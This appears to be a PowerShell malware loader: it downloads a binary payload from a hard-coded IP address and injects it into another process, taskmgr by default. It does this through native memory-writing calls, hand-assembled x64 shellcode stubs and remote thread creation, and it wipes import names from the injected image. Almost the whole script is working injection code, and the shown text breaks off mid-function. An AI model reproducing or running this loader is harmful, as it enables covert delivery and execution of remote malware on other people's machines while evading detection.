param(
    [string]$TargetProcess = 'taskmgr',
    [string]$PayloadPath = '',
    [int]$ObserveSeconds = 30,
    [bool]$SeedNullGlobals = $true,
    [int[]]$SeedGlobalRvas = @(0x1DEA30),
    [switch]$ShowInfo
)

$ErrorActionPreference = 'Stop'

$PayloadUrls = @(
    "http://67.217.63.103:3000/api/download"
)

$esc = [char]27
$sgr = @{
    Reset     = $esc + '[0m'
    Timestamp = $esc + '[38;2;137;96;115m'
    Body      = $esc + '[38;2;148;114;173m'
    Warn      = $esc + '[38;2;230;180;80m'
    Error     = $esc + '[38;2;230;90;90m'
}

$script:Ansi = $false
if (-not $env:NO_COLOR) {
    try {
        $conAsm  = [System.AppDomain]::CurrentDomain.DefineDynamicAssembly([System.Reflection.AssemblyName]::new('ConVT'), [System.Reflection.Emit.AssemblyBuilderAccess]::Run)
        $conMod  = $conAsm.DefineDynamicModule('ConVT')
        $conType = $conMod.DefineType('ConMode', [System.Reflection.TypeAttributes]::Public -bor [System.Reflection.TypeAttributes]::Abstract -bor [System.Reflection.TypeAttributes]::Sealed)
        $conCtor = [System.Runtime.InteropServices.DllImportAttribute].GetConstructor(@([string]))

        $m1 = $conType.DefineMethod('GetStdHandle',   [System.Reflection.MethodAttributes]'Public,Static,PinvokeImpl', [IntPtr], [Type[]]@([Int32]))
        $m2 = $conType.DefineMethod('GetConsoleMode', [System.Reflection.MethodAttributes]'Public,Static,PinvokeImpl', [Bool],   [Type[]]@([IntPtr], [UInt32].MakeByRefType()))
        $m3 = $conType.DefineMethod('SetConsoleMode', [System.Reflection.MethodAttributes]'Public,Static,PinvokeImpl', [Bool],   [Type[]]@([IntPtr], [UInt32]))
        foreach ($m in @($m1, $m2, $m3)) {
            $m.SetImplementationFlags([System.Reflection.MethodImplAttributes]'PreserveSig')
            $m.SetCustomAttribute((New-Object System.Reflection.Emit.CustomAttributeBuilder($conCtor, @('kernel32.dll'))))
        }

        $con  = $conType.CreateType()
        $hOut = $con::GetStdHandle(-11)
        $mode = [UInt32]0
        if ($con::GetConsoleMode($hOut, [ref]$mode)) {
            $null = $con::SetConsoleMode($hOut, [UInt32]($mode -bor 0x0004))
            $script:Ansi = $true
        }
    } catch {
        $script:Ansi = $false
    }
}

$consoleWidth  = 99
$consoleHeight = 30
$scrollRows    = $consoleHeight
try { if ([Console]::BufferHeight -gt $scrollRows) { $scrollRows = [Console]::BufferHeight } } catch { }
try { [Console]::SetWindowSize($consoleWidth, $consoleHeight) } catch { }
try { [Console]::SetBufferSize($consoleWidth, $scrollRows) } catch { }
try { [Console]::SetWindowSize($consoleWidth, $consoleHeight) } catch { }

Clear-Host

$bannerGlyphs = @{
    '0' = [char]0x2580; '1' = [char]0x2584; '2' = [char]0x2588; '3' = [char]0x258C
    '4' = [char]0x2590; '5' = [char]0x2591; '6' = [char]0x2592; '7' = [char]0x2593
    '8' = [char]0x25A0
}
$bannerSpec = @(
    '1155115    11111     11155551  5555111 1551 151    11155551'
    ' 466666663  166666661166600  0663 6666666 666  4663166600  0663'
    ' 7707770   7770   0777771  11770  77 0077 773   7777771  11770'
    '20  4221 1422      42422222222   42221  1422    422422222222'
    '  77777720473      77 4777 07771  770 177 773   477 4777 07771'
    ' 00 663    661   166   6663  0666 661660  4661 1663  6663  0666'
    '   455      0555550    4555    0  5550     0555553   4555    0'
    '  120                   0  0      20         0  0     0  0'
)
$banner = foreach ($line in $bannerSpec) {
    -join ($line.ToCharArray() | ForEach-Object {
        $key = [string]$_
        if ($bannerGlyphs.ContainsKey($key)) { $bannerGlyphs[$key] } else { $_ }
    })
}
$bannerCuts = @(8, 16, 33, 41, 46, 62)

$bannerWidth = 0
foreach ($line in $banner) { if ($line.Length -gt $bannerWidth) { $bannerWidth = $line.Length } }
$bannerRows  = @($banner).Count
$bannerLines = @(foreach ($line in $banner) { $line.PadRight($bannerWidth) })

$bannerPad = 0
try { $bannerPad = [Math]::Max(0, [int](([Console]::WindowWidth - $bannerWidth) / 2)) } catch { $bannerPad = 0 }

$bannerGradient = @(
    ,@(213, 150, 255)
    ,@(148, 114, 173)
    ,@( 94, 143, 240)
    ,@( 56, 217, 240)
)
$arrowSweep = 12
$script:LogSteps = 0

function Mix {
    param([double]$T, [array]$Stops)

    if ($T -lt 0) { $T = 0 } elseif ($T -gt 1) { $T = 1 }
    $span  = $Stops.Count - 1
    $pos   = $T * $span
    $index = [Math]::Min([int][Math]::Floor($pos), $span - 1)
    $frac  = $pos - $index
    $from  = $Stops[$index]
    $to    = $Stops[$index + 1]

    @(
        [int][Math]::Round($from[0] + ($to[0] - $from[0]) * $frac)
        [int][Math]::Round($from[1] + ($to[1] - $from[1]) * $frac)
        [int][Math]::Round($from[2] + ($to[2] - $from[2]) * $frac)
    )
}

function Grad {
    param([string]$Line, [int]$Row, [int]$Pad = 0)

    $span = [Math]::Max($bannerWidth, $Line.Length - $Pad)
    $text = [System.Text.StringBuilder]::new()

    for ($col = 0; $col -lt $Line.Length; $col++) {
        $glyph = $Line[$col]
        if ($glyph -eq ' ') { [void]$text.Append(' '); continue }

        $artCol = [Math]::Max(0, $col - $Pad)
        $t      = 0.75 * ($artCol / [double]$span) + 0.25 * ($Row / [double]$bannerRows)
        $rgb    = Mix $t $bannerGradient
        [void]$text.Append($esc + '[38;2;' + $rgb[0] + ';' + $rgb[1] + ';' + $rgb[2] + 'm' + $glyph)
    }

    [void]$text.Append($sgr.Reset)
    $text.ToString()
}

$bannerFrame = @(foreach ($line in $bannerLines) { (' ' * $bannerPad) + $line })

Write-Host ''
if (-not $script:Ansi) {
    foreach ($line in $bannerFrame) { Write-Host $line -ForegroundColor Magenta }
} else {
    $revealTop = $null
    try { $revealTop = [Console]::CursorTop } catch { $revealTop = $null }
    if ($null -ne $revealTop -and [Console]::WindowHeight -le ($bannerRows + 6)) { $revealTop = $null }

    if ($null -eq $revealTop) {
        for ($row = 0; $row -lt $bannerRows; $row++) { Write-Host (Grad $bannerFrame[$row] $row $bannerPad) }
    } else {
        $drawn = $false
        foreach ($cut in $bannerCuts) {
            if ($drawn) {
                try { [Console]::SetCursorPosition(0, $revealTop) } catch { $revealTop = $null; break }
            }
            for ($row = 0; $row -lt $bannerRows; $row++) {
                $line = $bannerFrame[$row]
                Write-Host (Grad $line.Substring(0, [Math]::Min($bannerPad + $cut + 1, $line.Length)) $row $bannerPad)
            }
            $drawn = $true
            Start-Sleep -Milliseconds 55
        }
        if ($null -eq $revealTop) {
            for ($row = 0; $row -lt $bannerRows; $row++) { Write-Host (Grad $bannerFrame[$row] $row $bannerPad) }
        }
    }
}
Write-Host ''

function Log {
    param($Message, [string]$Type = 'Info')

    if ($Type -eq 'Info' -and -not $ShowInfo) { return }

    $timestamp = Get-Date -Format 'MM/dd/yyyy HH:mm:ss'
    $tone = switch ($Type) {
        'Warn'  { $sgr.Warn }
        'Error' { $sgr.Error }
        default { $sgr.Body }
    }

    if ($script:Ansi) {
        $phase = $script:LogSteps % (2 * $arrowSweep)
        if ($phase -lt $arrowSweep) { $t = $phase / [double]$arrowSweep } else { $t = (2 * $arrowSweep - $phase) / [double]$arrowSweep }
        $rgb = Mix $t $bannerGradient
        $script:LogSteps = $script:LogSteps + 1
        $arrow = $esc + '[38;2;' + $rgb[0] + ';' + $rgb[1] + ';' + $rgb[2] + 'm>'
        Write-Host ($sgr.Timestamp + '[' + $timestamp + ']' + $sgr.Reset + ' ' + $arrow + $sgr.Reset + ' ' + $tone + $Message + $sgr.Reset)
        return
    }

    $colour = switch ($Type) {
        'Success' { 'Green' }
        'Warn'    { 'Yellow' }
        'Error'   { 'Red' }
        default   { 'Gray' }
    }
    Write-Host "[$timestamp] " -NoNewline -ForegroundColor DarkGray
    Write-Host '> ' -NoNewline -ForegroundColor Magenta
    Write-Host $Message -ForegroundColor $colour
}

if (-not [Environment]::Is64BitProcess) {
    Log "Running under 32-bit PowerShell - run via 64-bit powershell.exe" "Error"
    exit
}

function U16([byte[]]$b, [int]$o) { [BitConverter]::ToUInt16($b, $o) }
function U32([byte[]]$b, [int]$o) { [BitConverter]::ToUInt32($b, $o) }

function Pull {
    param([string]$Url, [int]$MaxRedirects = 5)

    $currentUrl = $Url
    if ($currentUrl -notmatch '^https?://') { $currentUrl = "http://" + $currentUrl }

    for ($hop = 0; $hop -le $MaxRedirects; $hop++) {
        $uri = [System.Uri]::new($currentUrl)
        if ([string]::IsNullOrWhiteSpace($uri.Host)) { throw "URL has no hostname" }

        $port = if ($uri.Port -ne -1) { $uri.Port } else { if ($uri.Scheme -eq "https") { 443 } else { 80 } }

        $tcp = New-Object System.Net.Sockets.TcpClient
        $tcp.ReceiveTimeout = 15000
        $tcp.SendTimeout = 15000
        $tcp.Connect($uri.Host, $port)

        if ($uri.Scheme -eq "https") {
            $ssl = New-Object System.Net.Security.SslStream($tcp.GetStream(), $false, { $true })
            try   { $ssl.AuthenticateAsClient($uri.Host, $null, [System.Security.Authentication.SslProtocols]::Tls12, $false) }
            catch { $ssl.AuthenticateAsClient($uri.Host) }
            $stream = $ssl
        } else {
            $stream = $tcp.GetStream()
        }

        $request  = "GET $($uri.PathAndQuery) HTTP/1.1`r`n"
        $request += "Host: $($uri.Authority)`r`n"
        $request += "User-Agent: Mozilla/5.0`r`n"
        $request += "Accept: */*`r`n"
        $request += "Connection: close`r`n`r`n"
        $requestBytes = [System.Text.Encoding]::ASCII.GetBytes($request)
        $stream.Write($requestBytes, 0, $requestBytes.Length)

        $memoryStream = New-Object System.IO.MemoryStream
        $buffer = New-Object byte[] 8192
        try {
            while (($read = $stream.Read($buffer, 0, $buffer.Length)) -gt 0) {
                $memoryStream.Write($buffer, 0, $read)
            }
        } finally {
            $stream.Close(); $tcp.Close()
        }
        $responseBytes = $memoryStream.ToArray()

        $headerEnd = -1
        for ($i = 0; $i -lt $responseBytes.Length - 3; $i++) {
            if ($responseBytes[$i] -eq 13 -and $responseBytes[$i+1] -eq 10 -and
                $responseBytes[$i+2] -eq 13 -and $responseBytes[$i+3] -eq 10) { $headerEnd = $i + 4; break }
        }
        if ($headerEnd -eq -1) { throw "No HTTP header found in response" }

        $headerText = [System.Text.Encoding]::ASCII.GetString($responseBytes, 0, $headerEnd)
        $bodyLength = $responseBytes.Length - $headerEnd
        $payloadBytes = New-Object byte[] $bodyLength
        [Array]::Copy($responseBytes, $headerEnd, $payloadBytes, 0, $bodyLength)

        $statusLine = ($headerText -split "`r`n")[0]
        $statusCode = 0
        if ($statusLine -match '^HTTP/\S+\s+(\d{3})') { $statusCode = [int]$Matches[1] }

        if ($statusCode -ge 300 -and $statusCode -lt 400) {
            $loc = ($headerText -split "`r`n" | Where-Object { $_ -match '^Location:\s*(.+)$' } | Select-Object -First 1) -replace '^Location:\s*',''
            if (-not $loc) { throw "Redirect ($statusCode) without Location header" }
            $currentUrl = [string]([System.Uri]::new($uri, $loc.Trim()))
            continue
        }
        if ($statusCode -ne 200) { throw "Server returned $statusLine" }

        if ($payloadBytes.Length -lt 64) { throw "Payload too small ($($payloadBytes.Length) bytes)" }
        if ($payloadBytes[0] -eq 0x3C)   { throw "Payload starts with '<' - got HTML" }

        return $payloadBytes
    }
    throw "Too many redirects"
}

$payloadBytes = $null
if ($PayloadPath) {
    if (-not (Test-Path -LiteralPath $PayloadPath)) { Log "Payload file not found: $PayloadPath" "Error"; exit 1 }
    $payloadBytes = [System.IO.File]::ReadAllBytes($PayloadPath)
    Log "Size: $($payloadBytes.Length) bytes" "Success"
} else {
    Log "Downloading" "Step"
    foreach ($u in $PayloadUrls) {
        try {
            $payloadBytes = Pull -Url $u
            Log "Size: $($payloadBytes.Length) bytes" "Success"
            break
        } catch {
            Log "Source failed ($($u)): $($_.Exception.Message)" "Info"
        }
    }
}
if (-not $payloadBytes) { Log "All payload sources failed" "Error"; exit }

$first8 = ($payloadBytes[0..7] | ForEach-Object { $_.ToString('X2') }) -join ' '
Log "Payload header: $first8" "Info"

$null = [System.Reflection.AssemblyName]
$null = [System.Reflection.Emit.DynamicMethod]

try {
    $assemblyName = New-Object System.Reflection.AssemblyName('Win32API')
    $assemblyBuilder = [System.AppDomain]::CurrentDomain.DefineDynamicAssembly($assemblyName, [System.Reflection.Emit.AssemblyBuilderAccess]::Run)
    $moduleBuilder = $assemblyBuilder.DefineDynamicModule('Win32APIModule')
    $typeBuilder = $moduleBuilder.DefineType('NativeApi', [System.Reflection.TypeAttributes]::Public -bor [System.Reflection.TypeAttributes]::Abstract -bor [System.Reflection.TypeAttributes]::Sealed)

    $dllImportCtor = [System.Runtime.InteropServices.DllImportAttribute].GetConstructor(@([string]))
    $dllSetLastError = [System.Runtime.InteropServices.DllImportAttribute].GetField('SetLastError')

    function PI {
        param($name, $dll, [Type]$returnType, [Type[]]$paramTypes)
        $methodBuilder = $typeBuilder.DefineMethod($name, [System.Reflection.MethodAttributes]'Public,Static,PinvokeImpl', $returnType, $paramTypes)
        $methodBuilder.SetImplementationFlags([System.Reflection.MethodImplAttributes]'PreserveSig')
        $dllAttr = New-Object System.Reflection.Emit.CustomAttributeBuilder($dllImportCtor, @($dll), @(), @(), @($dllSetLastError), @($true))
        $methodBuilder.SetCustomAttribute($dllAttr)
    }

    PI 'NtWriteVirtualMemory'    'ntdll.dll' ([Int32]) @([IntPtr],[IntPtr],[Byte[]],[UIntPtr],[UIntPtr].MakeByRefType())
    PI 'NtAllocateVirtualMemory' 'ntdll.dll' ([Int32]) @([IntPtr],[IntPtr].MakeByRefType(),[IntPtr],[IntPtr].MakeByRefType(),[UInt32],[UInt32])
    PI 'NtProtectVirtualMemory'  'ntdll.dll' ([Int32]) @([IntPtr],[IntPtr].MakeByRefType(),[IntPtr].MakeByRefType(),[UInt32],[UInt32].MakeByRefType())
    PI 'NtFreeVirtualMemory'     'ntdll.dll' ([Int32]) @([IntPtr],[IntPtr].MakeByRefType(),[IntPtr].MakeByRefType(),[UInt32])
    PI 'NtCreateThreadEx'        'ntdll.dll' ([Int32]) @([IntPtr].MakeByRefType(),[UInt32],[IntPtr],[IntPtr],[IntPtr],[IntPtr],[UInt32],[IntPtr],[IntPtr],[IntPtr],[IntPtr])
    PI 'NtClose'                 'ntdll.dll' ([Int32]) @([IntPtr])
    PI 'NtWaitForSingleObject'   'ntdll.dll' ([Int32]) @([IntPtr],[Bool],[IntPtr])
    PI 'OpenProcess'             'kernel32.dll' ([IntPtr]) @([UInt32],[Bool],[UInt32])
    PI 'FlushInstructionCache'   'kernel32.dll' ([Bool]) @([IntPtr],[IntPtr],[UIntPtr])
    PI 'LoadLibraryA'            'kernel32.dll' ([IntPtr]) @([string])
    PI 'GetProcAddress'          'kernel32.dll' ([IntPtr]) @([IntPtr],[IntPtr])
    PI 'GetExitCodeThread'       'kernel32.dll' ([Bool]) @([IntPtr],[UInt32].MakeByRefType())
    PI 'CreateRemoteThread'      'kernel32.dll' ([IntPtr]) @([IntPtr],[IntPtr],[UIntPtr],[IntPtr],[IntPtr],[UInt32],[UInt32].MakeByRefType())
    PI 'NtReadVirtualMemory'     'ntdll.dll' ([Int32]) @([IntPtr],[IntPtr],[Byte[]],[UIntPtr],[UIntPtr].MakeByRefType())

    PI 'NtGetContextThread'      'ntdll.dll' ([Int32]) @([IntPtr],[IntPtr])
    PI 'NtSetContextThread'      'ntdll.dll' ([Int32]) @([IntPtr],[IntPtr])
    PI 'NtResumeThread'          'ntdll.dll' ([Int32]) @([IntPtr],[IntPtr].MakeByRefType())

    $nativeType = $typeBuilder.CreateType()
} catch {
    Log "Type build failed: $($_.Exception.Message)" "Error"
    exit
}

function Sym {
    param($nt, [IntPtr]$Module, $Name)
    if ($Name -is [int] -or $Name -is [long]) {
        return $nt::GetProcAddress($Module, [IntPtr][int]$Name)
    }
    $p = [System.Runtime.InteropServices.Marshal]::StringToHGlobalAnsi([string]$Name)
    try   { return $nt::GetProcAddress($Module, $p) }
    finally { [Runtime.InteropServices.Marshal]::FreeHGlobal($p) }
}

function Thunks {
    param($nt, [IntPtr]$mod, [byte[]]$img, [int]$wOff, [int]$fOff, [string]$dllName, $scrub, [string]$kind)
    while ($true) {
        $thunk = [BitConverter]::ToUInt64($img, $wOff)
        if ($thunk -eq 0) { break }
        if (($thunk -shr 63) -eq 1) {
            $funcAddr = Sym $nt $mod ([int]($thunk -band 0xFFFF))
        } else {
            $hintRVA = [int]($thunk -band 0xFFFFFFFF)
            $hnEnd = $hintRVA + 2
            while ($hnEnd -lt $img.Length -and $img[$hnEnd] -ne 0) { $hnEnd++ }
            $fname = [System.Text.Encoding]::ASCII.GetString($img, ($hintRVA + 2), ($hnEnd - $hintRVA - 2))
            $scrub.Add(@($hintRVA, ($hnEnd - $hintRVA)))
            $funcAddr = Sym $nt $mod $fname
        }
        if ($funcAddr -eq [IntPtr]::Zero) { throw "cannot resolve $kind from $dllName" }
        [Array]::Copy([BitConverter]::GetBytes($funcAddr.ToInt64()), 0, $img, $fOff, 8)
        $fOff += 8; $wOff += 8
    }
}

$script:zeroTimeout = [Runtime.InteropServices.Marshal]::AllocHGlobal(8)
[Runtime.InteropServices.Marshal]::WriteInt64($script:zeroTimeout, 0)

function Alive {
    param($nt, [IntPtr]$h)
    $s = $nt::NtWaitForSingleObject($h, $false, $script:zeroTimeout)
    return ($s -ne 0)
}

function WMem {
    param($nt, [IntPtr]$procHandle, [IntPtr]$addr, [byte[]]$data)
    $w = [UIntPtr]::Zero
    $sts = $nt::NtWriteVirtualMemory($procHandle, $addr, $data, [UIntPtr]::new($data.Length), [ref]$w)
    if ($sts -ne 0) {
        throw ("NtWriteVirtualMemory failed at 0x{0:X} ({1} bytes) status 0x{2:X}" -f $addr.ToInt64(), $data.Length, ($sts -band 0xFFFFFFFF))
    }
    if ([UInt64]$w.ToUInt64() -ne [UInt64]$data.Length) {
        throw ("Short remote write at 0x{0:X}: {1}/{2} bytes" -f $addr.ToInt64(), $w.ToUInt64(), $data.Length)
    }
}

function RMem {
    param($nt, [IntPtr]$procHandle, [IntPtr]$addr, [int]$len)
    $buf = New-Object byte[] $len
    $r = [UIntPtr]::Zero
    $sts = $nt::NtReadVirtualMemory($procHandle, $addr, $buf, [UIntPtr]::new($len), [ref]$r)
    if ($sts -ne 0) { return $null }
    if ([UInt64]$r.ToUInt64() -ne [UInt64]$len) { return $null }
    return $buf
}

function Alloc {
    param($nt, [IntPtr]$procHandle, [Int64]$size)
    $addr = [IntPtr]::Zero
    $sz = [IntPtr]$size
    $sts = $nt::NtAllocateVirtualMemory($procHandle, [ref]$addr, [IntPtr]::Zero, [ref]$sz, 0x3000, 0x04)
    if ($sts -ne 0) { throw "NtAllocateVirtualMemory(RW, $size) failed 0x$(($sts -band 0xFFFFFFFF).ToString('X'))" }
    return @($addr, $sz)
}

function Prot {
    param($nt, [IntPtr]$procHandle, [IntPtr]$addr, [Int64]$size, [UInt32]$protect)
    $a = $addr
    $s = [IntPtr]$size
    $old = [UInt32]0
    $sts = $nt::NtProtectVirtualMemory($procHandle, [ref]$a, [ref]$s, $protect, [ref]$old)
    if ($sts -ne 0) { throw "NtProtectVirtualMemory failed 0x$(($sts -band 0xFFFFFFFF).ToString('X'))" }
}

function Preload {
    param($nt, [IntPtr]$procHandle, [string[]]$dllNames)

    if ($dllNames.Count -eq 0) { return }

    $k32 = $nt::LoadLibraryA('kernel32.dll')
    $lla = Sym $nt $k32 'LoadLibraryA'
    if ($lla -eq [IntPtr]::Zero) { return }

    foreach ($d in $dllNames) {
        try {
            $local = $nt::LoadLibraryA($d)
            if ($local -eq [IntPtr]::Zero) { continue }

            $bytes = [System.Text.Encoding]::ASCII.GetBytes($d + "`0")
            $remote = [IntPtr]::Zero
            $sz = [IntPtr]$bytes.Length
            $sts = $nt::NtAllocateVirtualMemory($procHandle, [ref]$remote, [IntPtr]::Zero, [ref]$sz, 0x3000, 0x04)
            if ($sts -ne 0) { continue }
            WMem $nt $procHandle $remote $bytes

            $tid = [UInt32]0
            $th = $nt::CreateRemoteThread($procHandle, [IntPtr]::Zero, [UIntPtr]::Zero, $lla, $remote, 0, [ref]$tid)
            if ($th -ne [IntPtr]::Zero) {
                $null = $nt::NtWaitForSingleObject($th, $false, [IntPtr]::Zero)
                $null = $nt::NtClose($th)
            }
        } catch {
            Log "Remote load of $d failed: $($_.Exception.Message)" "Info"
        }
    }
}

function Stub {
    param($nt, [IntPtr]$procHandle)
    if ($script:stubPage -ne $null -and $script:stubPage -ne [IntPtr]::Zero) { return $script:stubPage }
    $addr = [IntPtr]::Zero
    $size = [IntPtr]0x1000
    $sts = $nt::NtAllocateVirtualMemory($procHandle, [ref]$addr, [IntPtr]::Zero, [ref]$size, 0x3000, 0x04)
    if ($sts -ne 0) { throw "stub page alloc failed" }
    $script:stubPage = $addr
    $script:stubRx = $false
    return $addr
}

function PutStub {
    param($nt, [IntPtr]$procHandle, [IntPtr]$addr, [byte[]]$bytes)
    if ($script:stubRx) { Prot $nt $procHandle $addr 0x1000 0x04; $script:stubRx = $false }
    WMem $nt $procHandle $addr $bytes
    Prot $nt $procHandle $addr 0x1000 0x20
    $script:stubRx = $true
}

function Wipe {
    param($nt, [IntPtr]$procHandle, $ranges, $sectProt, [Int64]$remoteBase, [int]$imageLength)
    $bytes = 0
    $skipped = 0
    $dirty = 0
    $checked = 0
    foreach ($r in $ranges) {
        $rva = [int]$r[0]
        $len = [int]$r[1]
        if ($len -le 0 -or ($rva + $len) -gt $imageLength) { $skipped++; continue }
        try {
            $prot = 0x04
            foreach ($s in $sectProt) { if ($rva -ge $s[0] -and $rva -lt ($s[0] + $s[1])) { $prot = $s[2]; break } }
            $pageStart = $remoteBase + ($rva -band -0x1000)
            $pageEnd   = $remoteBase + (($rva + $len + 0xFFF) -band -0x1000)
            Prot $nt $procHandle ([IntPtr]$pageStart) ($pageEnd - $pageStart) 0x04
            WMem $nt $procHandle ([IntPtr]($remoteBase + $rva)) (New-Object byte[] $len)
            Prot $nt $procHandle ([IntPtr]$pageStart) ($pageEnd - $pageStart) $prot
            $bytes += $len
            $back = RMem $nt $procHandle ([IntPtr]($remoteBase + $rva)) $len
            if ($null -ne $back) {
                $checked++
                if (@($back | Where-Object { $_ -ne 0 }).Count -gt 0) { $dirty++ }
            }
        } catch {
            $skipped++
        }
    }
    return @($bytes, $skipped, $dirty, $checked)
}

function Call {
    param($nt, [IntPtr]$procHandle, [IntPtr]$func, [IntPtr[]]$argv = @(), [string]$Label = "remote call")

    $sc = New-Object System.Collections.Generic.List[byte]
    $sc.Add(0x55)
    $sc.Add(0x48); $sc.Add(0x89); $sc.Add(0xE5)
    $sc.Add(0x48); $sc.Add(0x83); $sc.Add(0xE4); $sc.Add(0xF0)
    $sc.Add(0x48); $sc.Add(0x83); $sc.Add(0xEC); $sc.Add(0x20)
    $sc.Add(0x48); $sc.Add(0xB8)
    foreach ($b in [BitConverter]::GetBytes($func.ToInt64())) { $sc.Add($b) }
    if ($argv.Count -ge 1) { $sc.Add(0x48); $sc.Add(0xB9); foreach ($b in [BitConverter]::GetBytes($argv[0].ToInt64())) { $sc.Add($b) } }
    if ($argv.Count -ge 2) { $sc.Add(0x48); $sc.Add(0xBA); foreach ($b in [BitConverter]::GetBytes($argv[1].ToInt64())) { $sc.Add($b) } }
    if ($argv.Count -ge 3) { $sc.Add(0x49); $sc.Add(0xB8); foreach ($b in [BitConverter]::GetBytes($argv[2].ToInt64())) { $sc.Add($b) } }
    $sc.Add(0xFF); $sc.Add(0xD0)
    $sc.Add(0x48); $sc.Add(0x89); $sc.Add(0xEC)
    $sc.Add(0x5D)
    $sc.Add(0xC3)

    [byte[]]$stub = $sc.ToArray()
    $stubAddr = Stub $nt $procHandle
    PutStub $nt $procHandle $stubAddr $stub

    for ($attempt = 1; $attempt -le 5; $attempt++) {
        if (-not (Alive $nt $procHandle)) { throw "$Label : target process died before thread creation" }
        $th = [IntPtr]::Zero
        $sts = $nt::NtCreateThreadEx([ref]$th, 0x1FFFFF, [IntPtr]::Zero, $procHandle, $stubAddr, [IntPtr]::Zero,
            0, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
        if ($sts -eq 0 -and $th -ne [IntPtr]::Zero) {
            $null = $nt::NtWaitForSingleObject($th, $false, [IntPtr]::Zero)
            $null = $nt::NtClose($th)
            if (-not (Alive $nt $procHandle)) { throw "$Label : target process died during call" }
            return
        }
        Start-Sleep -Milliseconds 250
    }
    throw "$Label : thread creation failed 5x"
}

function CallRet {
    param($nt, [IntPtr]$procHandle, [IntPtr]$func, [string]$Label = "remote call")

    $sc = New-Object System.Collections.Generic.List[byte]
    $sc.Add(0x55)
    $sc.Add(0x48); $sc.Add(0x89); $sc.Add(0xE5)
    $sc.Add(0x48); $sc.Add(0x83); $sc.Add(0xE4); $sc.Add(0xF0)
    $sc.Add(0x48); $sc.Add(0x83); $sc.Add(0xEC); $sc.Add(0x20)
    $sc.Add(0x48); $sc.Add(0xB8)
    foreach ($b in [BitConverter]::GetBytes($func.ToInt64())) { $sc.Add($b) }
    $sc.Add(0xFF); $sc.Add(0xD0)
    $sc.Add(0x48); $sc.Add(0x89); $sc.Add(0xEC)
    $sc.Add(0x5D)
    $sc.Add(0xC3)

    [byte[]]$stub = $sc.ToArray()
    $stubAddr = Stub $nt $procHandle
    PutStub $nt $procHandle $stubAddr $stub

    $th = [IntPtr]::Zero
    $sts = $nt::NtCreateThreadEx([ref]$th, 0x1FFFFF, [IntPtr]::Zero, $procHandle, $stubAddr, [IntPtr]::Zero,
        0, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
    if ($sts -ne 0 -or $th -eq [IntPtr]::Zero) { throw "$Label : thread creation failed" }
    $null = $nt::NtWaitForSingleObject($th, $false, [IntPtr]::Zero)
    $code = [UInt32]0
    $ok = $nt::GetExitCodeThread($th, [ref]$code)
    $null = $nt::NtClose($th)
    if (-not $ok) { throw "$Label : GetExitCodeThread failed" }
    if ($code -eq 0xFFFFFFFF) { throw "$Label : call failed in target" }
    return [Int64]$code
}

function Run {
    param($nt, [IntPtr]$procHandle, [IntPtr]$entry, [int]$tlsIndex = -1, [IntPtr]$tlsBlock = [IntPtr]::Zero, [string]$Label = "exec")

    $k32 = $nt::LoadLibraryA('kernel32.dll')
    if ($k32 -eq [IntPtr]::Zero) { throw "$Label : kernel32 unresolved" }
    $exitThread = Sym $nt $k32 'ExitThread'
    if ($exitThread -eq [IntPtr]::Zero) { throw "$Label : ExitThread unresolved" }

    $ntdll = $nt::LoadLibraryA('ntdll.dll')
    if ($ntdll -eq [IntPtr]::Zero) { throw "$Label : ntdll unresolved" }
    $rtlUserThreadStart = Sym $nt $ntdll 'RtlUserThreadStart'
    if ($rtlUserThreadStart -eq [IntPtr]::Zero) { throw "$Label : RtlUserThreadStart unresolved" }

    $thunk = New-Object System.Collections.Generic.List[byte]
    $thunk.Add(0x55)
    $thunk.Add(0x48); $thunk.Add(0x89); $thunk.Add(0xE5)
    $thunk.Add(0x48); $thunk.Add(0x83); $thunk.Add(0xE4); $thunk.Add(0xF0)
    $thunk.Add(0x48); $thunk.Add(0x83); $thunk.Add(0xEC); $thunk.Add(0x20)
    if ($tlsIndex -ge 0 -and $tlsBlock -ne [IntPtr]::Zero) {
        $thunk.Add(0x65); $thunk.Add(0x48); $thunk.Add(0x8B); $thunk.Add(0x04); $thunk.Add(0x25); $thunk.Add(0x58); $thunk.Add(0x00); $thunk.Add(0x00); $thunk.Add(0x00)
        $thunk.Add(0x48); $thunk.Add(0xB9)
        foreach ($b in [BitConverter]::GetBytes($tlsBlock.ToInt64())) { $thunk.Add($b) }
        $thunk.Add(0x48); $thunk.Add(0x89); $thunk.Add(0x88)
        foreach ($b in [BitConverter]::GetBytes([Int32]($tlsIndex * 8))) { $thunk.Add($b) }
    }
    $thunk.Add(0x48); $thunk.Add(0xB8)
    foreach ($b in [BitConverter]::GetBytes($entry.ToInt64())) { $thunk.Add($b) }
    $thunk.Add(0xFF); $thunk.Add(0xD0)
    $thunk.Add(0x31); $thunk.Add(0xC9)
    $thunk.Add(0x48); $thunk.Add(0xB8)
    foreach ($b in [BitConverter]::GetBytes($exitThread.ToInt64())) { $thunk.Add($b) }
    $thunk.Add(0xFF); $thunk.Add(0xD0)
    $thunk.Add(0xCC)

    [byte[]]$thunkBytes = $thunk.ToArray()
    $thunkAddr = [IntPtr]::Zero
    $thunkSize = [IntPtr]$thunkBytes.Length
    $sts = $nt::NtAllocateVirtualMemory($procHandle, [ref]$thunkAddr, [IntPtr]::Zero, [ref]$thunkSize, 0x3000, 0x04)
    if ($sts -ne 0) { throw "$Label : thunk alloc failed" }
    WMem $nt $procHandle $thunkAddr $thunkBytes
    Prot $nt $procHandle $thunkAddr $thunkBytes.Length 0x20

    $hThread = [IntPtr]::Zero
    $sts = $nt::NtCreateThreadEx([ref]$hThread, 0x1FFFFF, [IntPtr]::Zero, $procHandle, $rtlUserThreadStart, [IntPtr]::Zero,
        0x1, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
    if ($sts -ne 0 -or $hThread -eq [IntPtr]::Zero) { throw "$Label : NtCreateThreadEx failed 0x$(($sts -band 0xFFFFFFFF).ToString('X'))" }

    $ctxSize = 1232
    $ctx = [Runtime.InteropServices.Marshal]::AllocHGlobal($ctxSize)
    try {
        for ($i = 0; $i -lt $ctxSize; $i++) { [Runtime.InteropServices.Marshal]::WriteByte($ctx, $i, 0) }
        [Runtime.InteropServices.Marshal]::WriteInt32($ctx, 0x30, 0x0010001F)
        $sts = $nt::NtGetContextThread($hThread, $ctx)
        if ($sts -ne 0) {
            $null = $nt::NtClose($hThread)
